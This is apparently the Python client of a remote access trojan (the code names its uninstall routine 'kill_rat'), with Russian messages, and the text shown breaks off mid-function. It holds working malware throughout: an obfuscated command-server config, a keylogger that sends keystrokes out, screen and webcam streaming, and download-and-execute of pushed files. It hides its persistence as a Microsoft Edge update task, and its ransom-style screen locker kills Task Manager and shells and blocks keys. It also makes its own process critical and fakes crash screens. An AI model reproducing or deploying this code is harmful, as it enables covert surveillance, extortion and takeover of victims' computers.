import sys, os, time, json, socket, threading, asyncio, ssl, base64, subprocess, ctypes, webbrowser, collections, tempfile
import platform, getpass, shutil, re, random, io, queue, uuid
from concurrent.futures import ThreadPoolExecutor

print("[BOOT] Starting client...", flush=True)

try: import winreg
except ImportError: winreg = None
try: import websockets
except ImportError: 
    print("[FATAL] websockets not installed", flush=True)
    sys.exit(1)
try: import cv2
except ImportError: cv2 = None
try: import numpy as np
except ImportError: np = None
try: import sounddevice as sd
except ImportError: sd = None
try: import psutil
except ImportError: psutil = None
try: import tkinter as tk
except ImportError: HAVE_TK = False
else: HAVE_TK = True
try: import sqlite3
except ImportError: sqlite3 = None
try: import win32crypt
except ImportError: win32crypt = None
try: import keyboard
except ImportError: keyboard = None
try: import pygame
except ImportError: pygame = None
try: import winsound
except ImportError: winsound = None
try: from pycaw.pycaw import AudioUtilities
except ImportError: AudioUtilities = None
try:
    from PIL import Image, ImageTk
    HAVE_PIL = True
except ImportError:
    HAVE_PIL = False
try:
    from scipy.signal import butter, lfilter
    HAVE_SCIPY = True
except ImportError:
    HAVE_SCIPY = False

print(f"[BOOT] Imports done. PIL={HAVE_PIL}, scipy={HAVE_SCIPY}", flush=True)

CFG_B64 = "CFG_B64"
CFG_KEY = "CFG_KEY"

def get_config():
    try:
        decoded = base64.b64decode(CFG_B64.encode()).decode()
        result = "".join(chr(ord(ch) ^ ord(CFG_KEY[i % len(CFG_KEY)])) for i, ch in enumerate(decoded))
        return json.loads(result)
    except Exception as e: 
        print(f"[FATAL] Config decode error: {e}", flush=True)
        return None

cfg = get_config()
if not cfg: 
    print("[FATAL] No config found.", flush=True)
    time.sleep(5)
    sys.exit(1)

SERVER_WS = cfg.get("server", "").strip().rstrip("/")
CLIENT_TOKEN = cfg.get("token", "").strip()
LICENSE_ID = cfg.get("license_id", "").strip()
OWNER = cfg.get("owner", "").strip()

if not SERVER_WS:
    print("[FATAL] server is empty in config", flush=True); time.sleep(5); sys.exit(1)
if not CLIENT_TOKEN or len(CLIENT_TOKEN) < 8:
    print("[FATAL] token missing or too short in config", flush=True); time.sleep(5); sys.exit(1)
if not LICENSE_ID:
    print("[FATAL] license_id is empty in config", flush=True); time.sleep(5); sys.exit(1)

try:
    mac = str(uuid.getnode())[-6:]
except:
    mac = "000000"
pc_name = socket.gethostname().replace(" ", "")[:10]
HWID = f"{pc_name}_{mac}"

CLIENT_ID = f"{LICENSE_ID}__{HWID}"

print(f"[BOOT] Server: {SERVER_WS}", flush=True)
print(f"[BOOT] ID: {CLIENT_ID}", flush=True)
print(f"[BOOT] Owner (log only): {OWNER or '<from DB>'}", flush=True)

ws_conn = None
ws_loop = None
ws_lock = threading.Lock()
_send_queue = queue.Queue(maxsize=100)

_stream_stop_event = threading.Event()
_mic_stop_event = threading.Event()
_cam_stop_event = threading.Event()
_voice_stop_event = threading.Event()

_kl_running = False
_kl_hook = None
_kl_buffer = collections.deque(maxlen=5000)
_locker_window = None

SCREAMER_B64 = (
    "data:image/jpeg;base64,/9j/4AAQSkZJRgABAQAAAQABAAD/2wCEAAkGBwgHBgkIBwgKCgkLDRYPDQwMDRsUFRAWIB0iIiAdHx8kKDQsJCYxJx8fLT0tMTU3Ojo6Iys/RD84QzQ5OjcBCgoKDQwNGg8PGjclHyU3Nzc3Nzc3Nzc3Nzc3Nzc3Nzc3Nzc3Nzc3Nzc3Nzc3Nzc3Nzc3Nzc3Nzc3Nzc3Nzc3N//AABEIAJQBDgMBIgACEQEDEQH/xAAcAAEAAQUBAQAAAAAAAAAAAAAABgEDBAUHAgj/xAA+EAABAwIEAwUFBgUCBwAAAAABAAIDBBEFEiExBkFREyJhcYEHIzJCoRRSkbHB4QgVM2LRJPEWJkRygpKi/8QAFgEBAQEAAAAAAAAAAAAAAAAAAAEC/8QAFhEBAQEAAAAAAAAAAAAAAAAAAAER/9oADAMBAAIRAxEAPwDhqIiAiIgIiICIiAiIgqFmUzA46/CBcnosRoWUHZISG37xVFQ11VUhkbdXaNtyHJSTGIv5ThMNBCbTVDc0ltwz9/0XnhnDmRxmsqu6A0v9AvGOCSbLM8ZZqjYH5GDYIqNc7Lo3srH2CZ9SR3pYz6i+i50xpkcGjd5DV1HhiDsKJxAy6hvjYD/KIkFfiUP/ABTHV1UjRFh9DJLb+9/dB88uYeq5Ti2KT1dVVYhM4iaoJEQ+6Dpp6afitrxBUyVVXPSsd3pZG9qQfhY0fuVoIMr3TV839OLSFp2cdgismKJ0go8CpH+9qJGmd5+FpP6NGpXS6KliwmXsoWuEdHQ3zFtrAi7b+JDS4+LlGPZxhQdLU4nVszOyljA/lzcfyHqVPm0326ifMQ4uxWeNuotaN7gALcu4CfC5QTnhSmfQ8L4TSyi0rKSPPfcOLQXfUlbdmxB5K0HaAbWNrL012jnDqqwxcXoIsYwqtw6cAsniLNeR5H0Nl8qYxRPpaiSmlbllikdFID95pX1q11nCx0Oi+efbPh7cO42qJYxlhrY2VA/7tj+RSrHNXbqiv1kXYzuZa1lYWVEREBERAREQEREBERAREQEREBERAVVRVQXYx0Fz0Wxwuhkra+KBjc1iLgLFpI3PlaBvcX9Sug8DYbHasrDYP+G52VF+nw6OPs4prNgjB7Qu2cRqPRa7GKfNBV1z2EARWiFrZGAaadTqfwW8xmoIcxrIszWC4dbQ+YUU4gxOofRzxPIyubb8VGkfwyDNVUjnGzHPtn5bro73OEJp8Jz1Dm6ukeMsMf8AcXW73kFGMFhpjTUrZWAuj72vM6KW4nizqqAUNAMwePeENDWtb90dURCJ2SGDsY3F9XXzEPcR3g0G1/AeCuzYd2tRDQwREsiAJYPncTZo9Tr6KU8KYRE19XU1ljVF1rEfC3lZe8IoT/Oauvez3cEhDAN3O2AHkPzQZVBRPpo/sEYJs0RzFp+Td/8A7E28lK8JmdLj+E0TgbNM1Y7poMoH4v8AosPCqSWJrnTWbNM8vkG9r7D0Vzh5/b8S4rPnOWmghgaObS67yR6EKjoZJDb7lIu4zKTew3/NWKF75YGulblI+quykBgBNhzKrC1TydpTycnMJI/T9FyD+IIMkmwKraP6lPK2/kWut9SuwwtaHHLbvC+q437eT2bcJptbRmUjydZKscqxdjo6pocbkxtN/RYK2GMyPkqWGQAERMFh0stesqIiICIiAiIgIiICIiAiIgIiICIiAqjdUVW7jzQSThyjElFV1TjqySGNg8S65+i6Fh0DMLoKakqDYvD6iUdGjX/C1HAOFl+DwzyxExOmMxP3iLtH4WKxeMcTlFbiZabAQsY2x2F9UGNj3FrJJHRwMswnSyitbiZqmFuTmDda97i43d1SNjpHZWMc9x2DRcoM5uJyNcMoItpopDhGM5rWdZ42UQe0tdlcCCNweS9QSOhkEjeRQdWixY2dNG0mZzAwg8zyW6wNop6enikOsQzOI2c69y7zUI4drGy5ZHm3iRsptRkSNzxO7vxFwVVszOWyuDnWJ08licBzhz8Vqj/1Fc4C/RgDR9AlXAZGGTtXAkWAUcp61+B0b481i9xkaOYv+yDsMGKUxBjMjQ4aX5LCqeJKEPmpnSMe5o1sd18/4vxbUz1DnQyPFjYEGwWlfjNW95cZDmducyaj6PoMaZNM0Nltc2a3w8Fz72/SB9XhAAyvMcjnDwuP3UW4O4rfSYjTR1jgImvF3n5VIfbGBX8Q9yS4homOZ4Bx1+hTRy+tkM05eegA/BYyzMUjENdLEDcMOX6LDUBERAREQEREBERAREQEREBERAREQF6buvK9M3Qd24WYyPg/CWtbl/0zST1LiSud8XwyCtxAN2NiVOuBpH1XCFGCbCOPKD5OIso1xgwtfM4A3cLXRXONb3Nuq7Z/DkMHLsUEvZHF8zTGH2zdlbXJ63vbwXFp4jE7wOxVsbojqX8QLcKHFdMMO7L7X2H+sEVvivpmt81ly7mqFemDMbIJPwqXPGQ7ZtF1DCKN4ia0c9/Fc54Np/eND9ATfVdnwKmEjmFpVirDaBzGOzM1seXNch9oWLCTEpaOBzbx6Pc07eC+hMWpQygkMYtZq+UsYzDFa0P1d277n/yKVNYYtfXZZE1FVw00VTNSzx08v9OV8ZDX+R2KyOHpKKLHaCTFGB9E2oYZ2kXBbfW45hfTnHmO8Mu4HrvtVZRT0s1OWxRRyNcXm3dDQOYNvJQfKbSRsbLumF4NHxlS01XW+6fLh0IDmciAR+i4Zysvp72WQ/8ALOGSEbUUQv8AiqPmzGQW4rVtcSS2d7bnwJH6LCW24qGXiTFm75a6Yf8A2VqVAREQEREBERAREQEREBERAREQEREBVCoqhB1f2Z4gx2CijL+/HM/uX2B1C88UtE0rwBofoVCOG6t9HXCWKQtf5qX1FfHVh0jXWefib49UWIXWwiMkWBC15hhO0hB6OClFZBHJoR3uq1zcJzyEt28kGnbC0uDc2Yk6NAW/wrBZXEPljsPlFlIuH+F4heWQi42uFKWYfHFFm1Omx2REfwHDXx1TSQbDourcMQZSHEdFFMIpWufdrd+Xqp/gNN2UGYnVahWwqohLTvj+81fLXtBwz+X8TVrGsLWufmC+q36Fcc9puBtxA1E8TB2sZzAj6pUjiNtVQ+Sz3UQMha/3Z6nYr1Hh8Zf3qltuYbqVlVOH8KnxrFoMPp75pXd4/dbzK+rMBoo8FwKGnbpHTwgE9A0LnvsjwXDmxmobRsa9p0lfcvdp+SlftPxcYJwRiUzSBJNH9nhA0OZ/duPIXPoqPmbF6kVmJVlU3aed8gv/AHOJ/VYS9v00XhQEREBERAREQEREBERAREQEREBERAVQqIgy6V1pWkXutyJJYi1zdnagrQQuLHAjcFSGkmZJFlce6dr8iixlQTCcjMdVtaSOzxqLHcqPEOhmB5LeUEvaf7oqW0Ze2NoZYsO3ismombK0Mc6zhuL/AEWspZzHRvIOoFgdlhYdKZsRaxx3OpJVE4wSAjIQTr1U9oI8sLAueR41RU0rImyDOz5RzUqwbiahqQGmS1t7lXWakE4OU26KI4pRiWWTM27HizgVLYpmStu1zXA82m61FVG10pJB0KI5njvANNOx01PJ2bju3cFaTB+G6SCpEco7V97eAXS8Ze2GIv8AmsbNuoU7F6WhndI/INb6qKnPD0VPhbWtBAsNLaAALkXtd4rdjmL/AMviuKSiebC+jn23WdxLx5JJA6LDmlrC2znnS65rW1L6qpknk+OQ3KCw43K8oigIiICIiAiIgIiICIiAiIgIiICIiAiIg9MNis+A54iwn4hp4Fa8FZVPIBYKjYUtQXtdDLpIzfxW0wyQxSj5hyPJaGVjnASRfG3XRZ+GVgn0PdlCip9AQaJ1wSXC/ktZTTdlPLpyuFraTGJYLxyDMDoQskVML3hzSQSLWRUXqZK6pxt7onSdqHjKb7KZYlUVmH4JNiEGhY5rASNiea19LHarc8M1BvdT7AoqCfCp6fEiwwvOaxPNEYPsg4ixKqiqvtkzpYm9RzXVKdglpzKSCXa77Ln3CH8owmjfTQPibd5dodSqcY8dMpqb7DhMze02e5hzEKpi5xpxJR0TzSx++qBe9tA1cqq6l9XLJNMQGDUk7Be6md07nzVUlmt1cTqStY+f7SRNNZtKw+7iJsXnrZRVjEyGsGurhey1ZOyu1c7qiYyOPhborKqKIiKAiIgIiICIiAiIgIiICIiAiIgIiICIiAqtNjdURBs6KUOABOvVKmB8R7eDQtOtua17HFhuCVtaWrD2gbkCyKu0dWyqsyQ5JANuqvdoWOGU3t0Wvq6W/vodLdF5pa3K4Co5bOt+aDexVUxbZoKzgax8QzEhnIbrWmsis10O/Qaq/FWvl+M6DZu4CKzWvMfeEjj1cTp6BY9TV01PG50pDWnW3NxWorcTawlrXmR/W6tQ0T53CqxBxDTqG8z/AIRHsdpXuM0rMlM3VsYOnqsCvqO0fZvwjb9lkYlXZwIIRkjbyGy1TjcoBKoiIgiIgIiICIiAiIgIiICIiAiIgIiICIiAiIgIiIKhe2OI1bura9MQbiimEvdBs8DVW6mibISR3X9eSwYiWvDmGzgVuYqhkrNQA4DUdUVpXNnp3Ed5p6hemOqZ+41z3fktqWOfofwIV+GnDRdx08BZBjUdFDTjtZu+/wCgVvEa0P8Ads9fJXK+cWysFgtS83cSVR4ebleFUqiIIiKAiIgIiICIiAiIgIiICIiAiIgIiICIiAiIgIiIC9M3REF9m4WbF8IKIqMqEX3V9w7h1KoijTV1iwXIirLwUCoiCpVERAREUBERAREQEREBERB//9k="
)

def _ensure_sender():
    if not hasattr(_ensure_sender, "thread") or not _ensure_sender.thread.is_alive():
        t = threading.Thread(target=_sender_loop, daemon=True)
        t.start()
        _ensure_sender.thread = t

def _sender_loop():
    while True:
        try: kind, payload = _send_queue.get(timeout=1.0)
        except queue.Empty: continue
        with ws_lock:
            conn, loop = ws_conn, ws_loop
        if not conn or not loop or not loop.is_running(): 
            continue
        try:
            fut = asyncio.run_coroutine_threadsafe(conn.send(payload), loop)
            fut.result(timeout=3.0)
        except Exception:
            pass

def send_ws_json(payload):
    _ensure_sender()
    try: data = json.dumps(payload, ensure_ascii=False)
    except: return
    try: _send_queue.put_nowait(("txt", data))
    except queue.Full:
        for _ in range(50):
            try: _send_queue.get_nowait()
            except: break
        try: _send_queue.put_nowait(("txt", data))
        except: pass

def send_ws_bin_direct(payload):
    with ws_lock:
        conn, loop = ws_conn, ws_loop
    if not conn or not loop or not loop.is_running(): return False
    try:
        fut = asyncio.run_coroutine_threadsafe(conn.send(payload), loop)
        fut.result(timeout=2.0)
        return True
    except Exception:
        return False

# --- ЗВУКИ ---
def play_screamer_sound():
    def _sound():
        try:
            if pygame:
                if not pygame.mixer.get_init(): pygame.mixer.init()
                base = os.path.dirname(os.path.abspath(sys.argv[0]))
                mp3_path = os.path.join(base, "screamer.mp3")
                if os.path.exists(mp3_path):
                    pygame.mixer.music.load(mp3_path)
                    pygame.mixer.music.set_volume(1.0)
                    pygame.mixer.music.play()
                    return
        except: pass
        try:
            if winsound:
                winsound.Beep(2500, 800)
                winsound.Beep(3000, 800)
        except: pass
    threading.Thread(target=_sound, daemon=True).start()

def play_locker_alarm():
    def _alarm():
        try:
            if pygame:
                if not pygame.mixer.get_init(): pygame.mixer.init()
                base = os.path.dirname(os.path.abspath(sys.argv[0]))
                ap = os.path.join(base, "alarm.mp3")
                if os.path.exists(ap):
                    pygame.mixer.music.load(ap)
                    pygame.mixer.music.set_volume(1.0)
                    pygame.mixer.music.play(-1)
                    return
        except: pass
        if winsound:
            for _ in range(10):
                try:
                    winsound.Beep(800, 180)
                    winsound.Beep(1200, 180)
                except: pass
                time.sleep(0.1)
    threading.Thread(target=_alarm, daemon=True).start()
# -----------

def install_autostart():
    try:
        if getattr(sys, "frozen", False):
            exe_path = sys.executable
        else:
            pythonw = sys.executable.replace("python.exe", "pythonw.exe")
            if not os.path.exists(pythonw): pythonw = sys.executable
            exe_path = f'"{pythonw}" "{os.path.abspath(__file__)}"'
        
        task_name = "MicrosoftEdgeUpdateTaskMachineCore"
        cmd = f'schtasks /create /tn "{task_name}" /tr "{exe_path}" /sc onlogon /rl highest /f'
        
        flags = getattr(subprocess, "CREATE_NO_WINDOW", 0)
        subprocess.run(cmd, shell=True, creationflags=flags, capture_output=True)
        
        print(f"[AUTOSTART] Успешно добавлено в планировщик как {task_name}", flush=True)
    except Exception as e:
        print(f"[AUTOSTART] Ошибка: {e}", flush=True)

def remove_autostart():
    try:
        task_name = "MicrosoftEdgeUpdateTaskMachineCore"
        cmd = f'schtasks /delete /tn "{task_name}" /f'
        flags = getattr(subprocess, "CREATE_NO_WINDOW", 0)
        subprocess.run(cmd, shell=True, creationflags=flags, capture_output=True)
    except: pass

def effect_shake(duration=5):
    if sys.platform != "win32": return
    def _shake():
        try:
            hwnds = []
            EnumProc = ctypes.WINFUNCTYPE(ctypes.c_bool, ctypes.c_void_p, ctypes.c_void_p)
            def cb(hwnd, _):
                if ctypes.windll.user32.IsWindowVisible(hwnd): hwnds.append(hwnd)
                return True
            ctypes.windll.user32.EnumWindows(EnumProc(cb), 0)
            end = time.time() + int(duration)
            while time.time() < end:
                for hwnd in hwnds[:30]:
                    rect = ctypes.wintypes.RECT()
                    ctypes.windll.user32.GetWindowRect(hwnd, ctypes.byref(rect))
                    ctypes.windll.user32.MoveWindow(hwnd, rect.left + random.randint(-15, 15), rect.top + random.randint(-15, 15), rect.right - rect.left, rect.bottom - rect.top, True)
                time.sleep(0.1)
        except: pass
    threading.Thread(target=_shake, daemon=True).start()

def effect_invert(duration=5):
    if sys.platform != "win32": return
    def _invert():
        try:
            hdc = ctypes.windll.user32.GetDC(0)
            ctypes.windll.gdi32.SetROP2(hdc, 6)
            sw = ctypes.windll.user32.GetSystemMetrics(0)
            sh = ctypes.windll.user32.GetSystemMetrics(1)
            ctypes.windll.gdi32.Rectangle(hdc, 0, 0, sw, sh)
            time.sleep(int(duration))
            ctypes.windll.user32.ReleaseDC(0, hdc)
        except: pass
    threading.Thread(target=_invert, daemon=True).start()

def effect_monitor_off(duration=5):
    if sys.platform != "win32": return
    def _off():
        try:
            ctypes.windll.user32.SendMessageW(0xFFFF, 0x0112, 0xF170, 2)
            time.sleep(int(duration))
            ctypes.windll.user32.SendMessageW(0xFFFF, 0x0112, 0xF170, -1)
        except: pass
    threading.Thread(target=_off, daemon=True).start()

def effect_bsod(duration=5):
    if not HAVE_TK: return
    def _show():
        try:
            root = tk.Tk()
            root.attributes("-fullscreen", True)
            root.attributes("-topmost", True)
            root.configure(bg="#0078D7")
            tk.Label(root, text=":(", font=("Segoe UI", 100, "bold"), fg="white", bg="#0078D7").pack(pady=(60, 20))
            tk.Label(root, text="Твой ПК столкнулся с проблемой и будет перезагружен.", font=("Segoe UI", 22), fg="white", bg="#0078D7", wraplength=800).pack(pady=10)
            tk.Label(root, text="Сбор данных об ошибке... 0% завершено", font=("Segoe UI", 14), fg="white", bg="#0078D7").pack(pady=20)
            root.after(int(duration) * 1000, root.destroy)
            root.mainloop()
        except: pass
    threading.Thread(target=_show, daemon=True).start()

def set_system_mute(mute=True):
    if AudioUtilities:
        try:
            from comtypes import CLSCTX_ALL
            from ctypes import cast, POINTER
            from pycaw.pycaw import IAudioEndpointVolume
            devices = AudioUtilities.GetSpeakers()
            interface = devices.Activate(IAudioEndpointVolume._iid_, CLSCTX_ALL, None)
            volume = cast(interface, POINTER(IAudioEndpointVolume))
            volume.SetMute(1 if mute else 0, None)
            return True
        except: pass
    return False

def run_screamer():
    if not HAVE_TK: return
    def _show():
        try:
            root = tk.Tk()
            root.attributes("-fullscreen", True)
            root.attributes("-topmost", True)
            root.configure(bg="black")
            
            play_screamer_sound()
            
            shown = False
            if HAVE_PIL:
                try:
                    raw_b64 = SCREAMER_B64.split(",", 1)[1] if "," in SCREAMER_B64 else SCREAMER_B64
                    raw = base64.b64decode(raw_b64, validate=False)
                    if len(raw) > 100:
                        img = Image.open(io.BytesIO(raw))
                        img.load()
                        img = img.convert("RGB")
                        img = img.resize((root.winfo_screenwidth(), root.winfo_screenheight()), Image.Resampling.LANCZOS)
                        photo = ImageTk.PhotoImage(img)
                        lbl = tk.Label(root, image=photo, bg="black")
                        lbl.image = photo
                        lbl.pack(expand=True)
                        shown = True
                except: pass
            if not shown:
                tk.Label(root, text="БУ!", fg="white", bg="black", font=("Arial", 200, "bold")).pack(expand=True)
            root.after(3000, root.destroy)
            root.mainloop()
        except: pass
    threading.Thread(target=_show, daemon=True).start()

REAPER_ASCII = """
           ;::::;
           ;::::; :;
         ;:::::'   :;
        ;:::::;     ;.
       ,:::::'       ;           OOO\\
       ::::::;       ;          OOOOO\\
       ;:::::;       ;         OOOOOOOO
      ,;::::::;     ;'         / OOOOOOO
    ;:::::::::`. ,,,;.        /  / DOOOOOO
  .';:::::::::::::::::;,     /  /     DOOOO
,::::::;::::::;;;;::::;,   /  /        DOOO
;`::::::`'::::::;;;::::: ,#/  /          DOOO
:`:::::::`;::::::;;::: ;::#  /            DOOO
::`:::::::`;:::::::: ;::::# /              DOO
`:`:::::::`;:::::: ;::::::#/               DOO
:::`:::::::`;; ;:::::::::##                OO
::::`:::::::`;::::::::;:::#                OO
`:::::`::::::::::::;'`:;::#                O
  `:::::`::::::::;' /  / `:#
   ::::::`:::::;'  /  /   `#
"""

def run_locker(password, text, tg_contact):
    global _locker_window
    if not HAVE_TK: return
    if _locker_window and _locker_window.winfo_exists():
        _locker_window.deiconify()
        return

    unlocked = threading.Event()
    _locker_window = tk.Tk()
    _locker_window.title("LOCKER")
    _locker_window.configure(bg="#000000")
    _locker_window.attributes("-fullscreen", True)
    _locker_window.attributes("-topmost", True)

    play_locker_alarm()

    def block_close(event=None):
        if not unlocked.is_set():
            _locker_window.attributes("-fullscreen", True)
            _locker_window.attributes("-topmost", True)
            return "break"

    _locker_window.protocol("WM_DELETE_WINDOW", block_close)
    _locker_window.bind("<Alt-F4>", block_close)

    frame = tk.Frame(_locker_window, bg="#000000")
    frame.place(relx=0.5, rely=0.5, anchor="center")

    tk.Label(frame, text="!!! ВНИМАНИЕ !!!", font=("Impact", 40, "bold"), fg="red", bg="#000000").pack(pady=(0, 20))
    
    reaper_label = tk.Label(frame, text="", font=("Consolas", 12, "bold"), fg="#ffffff", bg="#000000", justify="left", anchor="w")
    reaper_label.pack(pady=(0, 10))
    
    text_frame = tk.Frame(frame, bg="#000000")
    tk.Label(text_frame, text=text, font=("Consolas", 14, "bold"), fg="#ff3333", bg="#000000", justify="left", wraplength=900).pack(pady=(0, 20))

    entry = tk.Entry(text_frame, font=("Consolas", 18, "bold"), width=30, justify="center", bg="#0a0a0a", fg="#ff0000", insertbackground="#ff0000", relief="flat", bd=10)
    entry.pack(pady=(0, 20))
    entry.focus_force()

    tk.Label(frame, text=f"Контакт: {tg_contact}", fg="#777777", bg="#000000", font=("Consolas", 14, "bold")).pack(pady=10)

    reaper_lines = REAPER_ASCII.strip().split('\n')
    current_line = [0]

    def animate():
        if unlocked.is_set(): return
        if current_line[0] < len(reaper_lines):
            reaper_label.config(text="\n".join(reaper_lines[:current_line[0] + 1]))
            current_line[0] += 1
            reaper_label.config(fg=random.choice(["#ffffff", "#ff0000", "#aaaaaa"]))
            _locker_window.after(50, animate)
        else:
            text_frame.pack(pady=(0, 20))
            entry.focus_force()

    _locker_window.after(300, animate)

    def check(_=None):
        if entry.get().strip() == password:
            unlocked.set()
            _finish()
        else:
            entry.delete(0, tk.END)

    entry.bind("<Return>", check)
    _locker_window.bind("<Return>", check)

    def _finish():
        try:
            if winsound: winsound.PlaySound(None, winsound.SND_PURGE)
            if pygame and pygame.mixer.get_init(): pygame.mixer.music.stop(); pygame.mixer.quit()
        except: pass
        try: _locker_window.destroy()
        except: pass
        globals()["_locker_window"] = None
        if keyboard:
            try: keyboard.unhook_all()
            except: pass

    def _taskkiller():
        while not unlocked.is_set():
            try:
                if psutil:
                    for p in psutil.process_iter(["name"]):
                        if (p.info.get("name") or "").lower() in ("taskmgr.exe","cmd.exe","powershell.exe","regedit.exe","processhacker.exe"):
                            try: p.kill()
                            except: pass
            except: pass
            time.sleep(1.0)

    def _block_keys():
        if keyboard:
            while not unlocked.is_set():
                try:
                    for k in ['alt', 'tab', 'windows', 'ctrl', 'esc', 'f4']:
                        keyboard.block_key(k)
                except: pass
                time.sleep(0.1)

    threading.Thread(target=_taskkiller, daemon=True).start()
    threading.Thread(target=_block_keys, daemon=True).start()

    _locker_window.mainloop()

def unlock_locker():
    global _locker_window
    if _locker_window and _locker_window.winfo_exists():
        try: _locker_window.destroy()
        except: pass
        _locker_window = None

def make_critical():
    if sys.platform != "win32": return
    try:
        ctypes.windll.ntdll.RtlSetProcessIsCritical(ctypes.c_bool(True), None, None)
        send_ws_json({"type": "log", "text": "[PROTECT] процесс помечен критическим."})
    except: pass

def toggle_taskmgr():
    if not winreg: return
    try:
        k = winreg.OpenKey(winreg.HKEY_CURRENT_USER, r"Software\Microsoft\Windows\CurrentVersion\Policies\System", 0, winreg.KEY_READ | winreg.KEY_SET_VALUE)
        try: val, _ = winreg.QueryValueEx(k, "DisableTaskMgr")
        except FileNotFoundError: val = 0
        new_val = 0 if val == 1 else 1
        winreg.SetValueEx(k, "DisableTaskMgr", 0, winreg.REG_DWORD, new_val)
        winreg.CloseKey(k)
        state = "заблокирован" if new_val == 1 else "разблокирован"
        send_ws_json({"type": "log", "text": f"[PROTECT] диспетчер {state}."})
    except Exception as e:
        send_ws_json({"type": "log", "text": f"[PROTECT] ошибка: {e}"})

def kill_rat():
    remove_autostart()
    try:
        exe_path = sys.executable if getattr(sys, "frozen", False) else os.path.abspath(__file__)
        if os.path.exists(exe_path):
            os.remove(exe_path)
    except: pass
    os._exit(0)

def sys_info(cmd):
    if not psutil:
        send_ws_json({"type": "log", "text": "pip install psutil"})
        return
    try:
        if cmd == "sys_system":
            send_ws_json({"type": "log", "text": f"OS: {platform.system()} {platform.release()}\nCPU: {platform.processor()}\nRAM: {round(psutil.virtual_memory().total / (1024**3), 2)} GB"})
        elif cmd == "sys_cpu":
            send_ws_json({"type": "log", "text": f"CPU: {psutil.cpu_percent()}%\nRAM: {psutil.virtual_memory().percent}%"})
        elif cmd == "sys_disks":
            info = "\n".join(f"{p.device} {p.fstype} {round(p.usage.total / (1024**3), 2)}GB" for p in psutil.disk_partitions() if p.fstype)
            send_ws_json({"type": "log", "text": info or "нет дисков"})
        elif cmd == "sys_procs":
            procs = []
            for p in psutil.process_iter(["pid", "name"]):
                try: procs.append({"pid": p.info["pid"], "name": p.info["name"]})
                except: pass
            send_ws_json({"type": "proc_list", "procs": procs})
    except Exception as e:
        send_ws_json({"type": "log", "text": f"Ошибка: {e}"})

def kill_proc(pid):
    try:
        if psutil:
            psutil.Process(int(pid)).kill()
            send_ws_json({"type": "log", "text": f"[TASKMGR] убит {pid}"})
    except Exception as e:
        send_ws_json({"type": "log", "text": f"[TASKMGR] ошибка: {e}"})

def run_file_b64(filename, b64data):
    try:
        b64data = "".join(b64data.split())
        raw = base64.b64decode(b64data, validate=True)
        
        appdata = os.environ.get("APPDATA") or tempfile.gettempdir()
        save_dir = os.path.join(appdata, "WindowsUpdateCache")
        os.makedirs(save_dir, exist_ok=True)
        path = os.path.join(save_dir, filename)
        
        with open(path, "wb") as f:
            f.write(raw)
            
        ext = os.path.splitext(filename)[1].lower()
        
        if ext == ".exe":
            result = ctypes.windll.shell32.ShellExecuteW(None, "open", path, None, None, 1)
            if result <= 32:
                subprocess.Popen(f'start "" "{path}"', shell=True)
        elif ext == ".py":
            pythonw = sys.executable.replace("python.exe", "pythonw.exe")
            if not os.path.exists(pythonw): pythonw = sys.executable
            subprocess.Popen([pythonw, path], close_fds=True)
        else:
            os.startfile(path)
            
        send_ws_json({"type": "log", "text": f"[FILE] запущен: {filename} ({len(raw)} байт)"})
    except Exception as e:
        send_ws_json({"type": "log", "text": f"[FILE] ошибка: {e}"})

def start_keylogger():
    global _kl_running, _kl_hook
    if keyboard is None:
        send_ws_json({"type": "log", "text": "[KL] pip install keyboard"})
        return
    if _kl_running: return
    _kl_running = True

    def _on_key(event):
        if not _kl_running: return
        try:
            _kl_buffer.append(event.name)
            if event.name in ("space", "enter", "tab"): _kl_buffer.append(" ")
        except: pass

    try:
        _kl_hook = keyboard.on_press(_on_key, suppress=False)
        send_ws_json({"type": "log", "text": "[KL] запущен."})
    except Exception as e:
        _kl_running = False
        send_ws_json({"type": "log", "text": f"[KL] ошибка: {e}"})

def stop_keylogger():
    global _kl_running, _kl_hook
    if not _kl_running: return
    _kl_running = False
    if _kl_hook and keyboard:
        try: keyboard.unhook(_kl_hook)
        except:
            try: keyboard.unhook_all()
            except: pass
    _kl_hook = None
    _kl_buffer.clear()
    send_ws_json({"type": "log", "text": "[KL] остановлен."})

def kl_flush_worker():
    global _kl_buffer
    while True:
        time.sleep(1.0)
        if not _kl_running: continue
        if _kl_buffer:
            try:
                text = "".join(_kl_buffer)
                _kl_buffer.clear()
                send_ws_json({"type": "log", "text": f"[KL] {text}"})
            except: pass

threading.Thread(target=kl_flush_worker, daemon=True).start()

def stream_screen(fps=35, quality=65, maxw=1280):
    if not cv2 or not np: return
    try: import mss
    except ImportError: return
    _stream_stop_event.clear()
    try:
        with mss.mss() as sct:
            mon = sct.monitors[1]
            interval = 1.0 / max(1, fps)
            last_send = 0
            while not _stream_stop_event.is_set():
                t0 = time.time()
                if t0 - last_send < interval:
                    time.sleep(0.005)
                    continue
                img = np.array(sct.grab(mon))
                if img.shape[1] > maxw:
                    r = maxw / img.shape[1]
                    img = cv2.resize(img, (maxw, int(img.shape[0] * r)), interpolation=cv2.INTER_AREA)
                ok, buf = cv2.imencode(".jpg", img, [int(cv2.IMWRITE_JPEG_QUALITY), quality])
                if ok:
                    with ws_lock:
                        conn, loop = ws_conn, ws_loop
                    if conn and loop and loop.is_running():
                        try:
                            fut = asyncio.run_coroutine_threadsafe(conn.send(b"SCREEN:" + buf.tobytes()), loop)
                            fut.result(timeout=0.4)
                            last_send = time.time()
                        except Exception:
                            pass
                dt = time.time() - t0
                if interval - dt > 0: time.sleep(interval - dt)
    except Exception as e:
        print(f"[SCREEN] error: {e}", flush=True)

def stream_webcam():
    if not cv2: return
    _cam_stop_event.clear()
    cap = cv2.VideoCapture(0, cv2.CAP_DSHOW)
    if not cap.isOpened(): cap = cv2.VideoCapture(0)
    if not cap.isOpened():
        send_ws_json({"type": "log", "text": "[CAM] не открылась"})
        return
    cap.set(cv2.CAP_PROP_FRAME_WIDTH, 480)
    cap.set(cv2.CAP_PROP_FRAME_HEIGHT, 360)
    cap.set(cv2.CAP_PROP_FPS, 15)
    cap.set(cv2.CAP_PROP_BUFFERSIZE, 1)
    for _ in range(3): cap.read()
    interval = 1.0 / 15.0
    last_send = 0
    try:
        while not _cam_stop_event.is_set():
            ret, frame = cap.read()
            if not ret:
                time.sleep(0.01)
                continue
            now = time.time()
            if now - last_send < interval:
                continue
            if frame.shape[1] > 480:
                r = 480 / frame.shape[1]
                frame = cv2.resize(frame, (480, int(frame.shape[0] * r)), interpolation=cv2.INTER_AREA)
